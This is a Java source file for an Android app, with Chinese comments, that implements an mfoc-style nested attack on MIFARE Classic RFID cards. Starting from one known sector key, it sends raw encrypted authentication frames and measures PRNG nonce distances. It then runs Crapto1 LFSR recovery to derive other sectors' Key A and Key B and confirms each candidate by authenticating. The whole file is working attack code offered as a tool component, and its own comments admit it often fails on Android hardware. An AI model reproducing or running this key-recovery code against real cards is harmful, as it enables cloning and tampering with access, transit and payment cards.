package com.helirfid;

import android.nfc.Tag;
import android.nfc.tech.MifareClassic;
import android.nfc.tech.NfcA;

import java.io.IOException;
import java.util.Arrays;

/**
 * Nested attack（mfoc 風格）：用一把已知金鑰推同卡其他扇區的金鑰。
 *
 * 流程（對照 mfoc.c 的 mf_enhanced_auth）：
 *   1) 用已知金鑰認證 exploit 扇區（MifareClassic.authenticateSectorWithKeyA/B）
 *   2) 以 raw transceive 送「加密的 auth 指令」→ 讀回加密 nonce，量測 PRNG 距離（mode 'd'）
 *   3) 對目標扇區送加密 auth 指令 → 讀回 NtEnc（mode 'r'）
 *   4) 用 median 距離推測 NtProbe → Ks1 = NtEnc ^ NtProbe → Crapto1.lfsrRecovery32
 *      → lfsrRollbackWord → getLfsr 得候選 key → 用 authenticateSectorWithKeyA/B 驗證
 *
 * 重要限制：mfoc 的 nested 需要控制 parity 位元與 CRC（raw frame）。
 * Android 的 NFC 堆疊只提供 NfcA.transceive（自動加 CRC、自動算 parity），
 * 因此加密 auth 指令的 parity 只有約 1/16（4 bytes）機率剛好對；
 * 若裝置/卡片一直拒絕，會回報 RAW_UNSUPPORTED 並建議改用 PN532 / ACR122U。
 */
public class NestedAttack {

    public interface Progress { void onProgress(String msg); }

    public static class Result {
        public boolean ok;
        public String keyA;
        public String keyB;
        public int targetSector;
        public String code = "";
        public String message = "";
    }

    private static final int DIST_COUNT = 8;
    private static final int TOLERANCE = 200;

    private static int toInt(byte[] b, int off) {
        return ((b[off] & 0xFF) << 24) | ((b[off + 1] & 0xFF) << 16)
                | ((b[off + 2] & 0xFF) << 8) | (b[off + 3] & 0xFF);
    }

    private static byte[] crcA(byte[] data, int len) {
        int crc = 0x6363;
        for (int i = 0; i < len; i++) {
            int ch = data[i] & 0xFF;
            ch ^= (crc & 0xFF);
            ch ^= (ch << 4) & 0xFF;
            crc = ((crc >>> 8) ^ (ch << 8) ^ (ch << 3) ^ (ch >>> 4)) & 0xFFFF;
        }
        return new byte[]{(byte) (crc & 0xFF), (byte) ((crc >>> 8) & 0xFF)};
    }

    private static int oddParity(byte b) {
        return (Integer.bitCount(b & 0xFF) & 1) ^ 1;
    }

    /** 用已知金鑰對目標扇區做 nested attack */
    public static Result attack(Tag tag, int exploitSector, byte[] exploitKey, boolean exploitKeyA,
                                int targetSector, boolean targetKeyA, Progress p) {
        Result r = new Result();
        r.targetSector = targetSector;
        MifareClassic mfc = MifareClassic.get(tag);
        NfcA nfcA = NfcA.get(tag);
        if (mfc == null || nfcA == null) {
            r.code = "NOT_CLASSIC";
            r.message = "這張卡不是 MIFARE Classic";
            return r;
        }

        byte[] uidB = tag.getId();
        if (uidB == null || uidB.length < 4) {
            r.code = "NO_UID";
            r.message = "讀不到 UID";
            return r;
        }
        int uid = toInt(uidB, uidB.length - 4);

        try {
            int exploitBlock = mfc.sectorToBlock(exploitSector);
            int targetBlock = mfc.sectorToBlock(targetSector);

            // 1) 已知金鑰認證（Android 內建，確認金鑰正確）
            boolean authOk = exploitKeyA
                    ? mfc.authenticateSectorWithKeyA(exploitSector, exploitKey)
                    : mfc.authenticateSectorWithKeyB(exploitSector, exploitKey);
            if (!authOk) {
                r.code = "AUTH_FAILED";
                r.message = "已知金鑰認證失敗（sector " + exploitSector + "）";
                return r;
            }

            nfcA.connect();

            // 2) 取明文 nonce（raw transceive：0x60/0x61 + block）
            byte[] ntResp = nfcA.transceive(new byte[]{
                    (byte) (exploitKeyA ? 0x60 : 0x61), (byte) exploitBlock});
            if (ntResp == null || ntResp.length < 4) {
                r.code = "NONCE";
                r.message = "取不到 nonce（卡片距離不穩）";
                return r;
            }
            int nt = toInt(ntResp, 0);

            if (!Crapto1.validatePrngNonce(nt)) {
                r.code = "NOT_VULNERABLE";
                r.message = "卡片 PRNG 不是弱 PRNG（可能是 EV1 / 已修正）→ 無法用 nested attack";
                return r;
            }

            // 3) 量測 PRNG 距離（mode 'd'）— 需要送「加密 auth 指令」，Android 只能盡量試
            int[] distances = new int[DIST_COUNT];
            int got = 0;
            int rawFail = 0;
            for (int attempt = 0; attempt < DIST_COUNT * 8 && got < DIST_COUNT; attempt++) {
                if (p != null) p.onProgress("量測距離 " + (got + 1) + "/" + DIST_COUNT);
                int dist = measureDistance(nfcA, mfc, exploitKey, exploitKeyA, exploitBlock,
                        exploitSector, uid, nt);
                if (dist < 0) {
                    rawFail++;
                    if (rawFail >= 24) break;
                    continue;
                }
                distances[got++] = dist;
            }

            if (got == 0) {
                r.code = "RAW_UNSUPPORTED";
                r.message = "無法送出加密 auth 指令（Android NFC 無法控制 parity/CRC）\n"
                        + "→ 這台裝置/卡片無法做 mfoc nested；請改用 PN532 / ACR122U，或把金鑰加進字典";
                return r;
            }

            Arrays.sort(distances, 0, got);
            int median = distances[got / 2];
            if (p != null) p.onProgress("距離中位數 " + median + "，開始還原金鑰…");

            // 4) mode 'r'：對目標扇區送加密 auth 指令，讀回 NtEnc
            int ntEnc = -1;
            for (int attempt = 0; attempt < 48 && ntEnc == -1; attempt++) {
                ntEnc = sendEncryptedAuth(nfcA, exploitKey, exploitKeyA, exploitBlock, exploitSector,
                        uid, nt, targetBlock, targetKeyA);
            }
            if (ntEnc == -1) {
                r.code = "RAW_UNSUPPORTED";
                r.message = "送不出目標扇區的加密 auth 指令（Android NFC 的 parity/CRC 限制）";
                return r;
            }

            // 5) 逐一試 NtProbe（median ± tolerance，步進 2）→ lfsr_recovery32 → rollback → 驗證
            int ntProbe = Crapto1.prngSuccessor(nt, median - TOLERANCE);
            int verified = 0;
            for (int m = median - TOLERANCE; m <= median + TOLERANCE; m += 2) {
                int ks1 = ntEnc ^ ntProbe;
                int[] states = Crapto1.lfsrRecovery32(ks1, ntProbe ^ uid);
                for (int i = 0; i < states.length / 2; i++) {
                    Crapto1.State st = new Crapto1.State(states[i * 2], states[i * 2 + 1]);
                    Crapto1.lfsrRollbackWord(st, ntProbe ^ uid, 0);
                    long lfsr = Crapto1.getLfsr(st);
                    byte[] key = new byte[6];
                    for (int k = 0; k < 6; k++) key[k] = (byte) ((lfsr >>> (40 - k * 8)) & 0xFF);
                    verified++;
                    if (targetKeyA) {
                        if (mfc.authenticateSectorWithKeyA(targetSector, key)) {
                            r.ok = true;
                            r.keyA = NfcUid.hex(key);
                            r.code = "OK";
                            r.message = "nested attack 成功（sector " + targetSector + "）";
                            return r;
                        }
                    } else {
                        if (mfc.authenticateSectorWithKeyB(targetSector, key)) {
                            r.ok = true;
                            r.keyB = NfcUid.hex(key);
                            r.code = "OK";
                            r.message = "nested attack 成功（sector " + targetSector + "）";
                            return r;
                        }
                    }
                    if (verified > 20000) break;
                }
                ntProbe = Crapto1.prngSuccessor(ntProbe, 2);
                if (verified > 20000) break;
            }

            r.code = "NOT_FOUND";
            r.message = "nested 還原失敗（已驗證 " + verified + " 個候選金鑰）";
            return r;
        } catch (Exception e) {
            r.code = "ERROR";
            r.message = "錯誤：" + e.getMessage();
            return r;
        } finally {
            try { nfcA.close(); } catch (Exception ignored) {}
        }
    }

    /**
     * 送「加密的 auth 指令」量測 PRNG 距離（mfoc mode 'd' 的簡化版）。
     * 回傳 PRNG 距離；失敗回傳 -1。
     */
    private static int measureDistance(NfcA nfcA, MifareClassic mfc, byte[] key, boolean keyA,
                                       int exploitBlock, int exploitSector, int uid, int nt) {
        try {
            int ntLast = sendEncryptedAuth(nfcA, key, keyA, exploitBlock, exploitSector, uid, nt, exploitBlock, keyA);
            if (ntLast < 0) return -1;
            return Crapto1.nonceDistance(nt, ntLast);
        } catch (Exception e) {
            return -1;
        }
    }

    /**
     * 用已知金鑰算出「加密的 auth 指令」（4 bytes：cmd + block + CRC）並用 raw transceive 送出，
     * 讀回 4-byte 回應並用同一把金鑰的 crypto1 state 解出明文 nonce。
     * 回傳明文 nonce；失敗回傳 -1。
     */
    private static int sendEncryptedAuth(NfcA nfcA, byte[] key, boolean keyA, int exploitBlock,
                                         int exploitSector, int uid, int nt, int targetBlock,
                                         boolean targetKeyA) {
        try {
            Crapto1.State pcs = Crapto1.create(toLong(key));
            Crapto1.crypto1Word(pcs, nt ^ uid, 0);

            byte[] auth = new byte[]{(byte) (targetKeyA ? 0x60 : 0x61), (byte) targetBlock, 0, 0};
            byte[] crc = crcA(auth, 2);
            auth[2] = crc[0];
            auth[3] = crc[1];

            byte[] enc = new byte[4];
            for (int i = 0; i < 4; i++) {
                enc[i] = (byte) (Crapto1.crypto1Byte(pcs, 0, 0) ^ auth[i]);
            }

            byte[] rx = nfcA.transceive(enc);
            if (rx == null || rx.length < 4) return -1;

            int rxInt = toInt(rx, 0);
            Crapto1.State pcs2 = Crapto1.create(toLong(key));
            int ntPlain = rxInt ^ Crapto1.crypto1Word(pcs2, rxInt ^ uid, 1);
            return ntPlain;
        } catch (IOException e) {
            return -1;
        } catch (Exception e) {
            return -1;
        }
    }

    private static long toLong(byte[] b) {
        long v = 0;
        for (int i = 0; i < b.length; i++) v = (v << 8) | (b[i] & 0xFF);
        return v;
    }
}
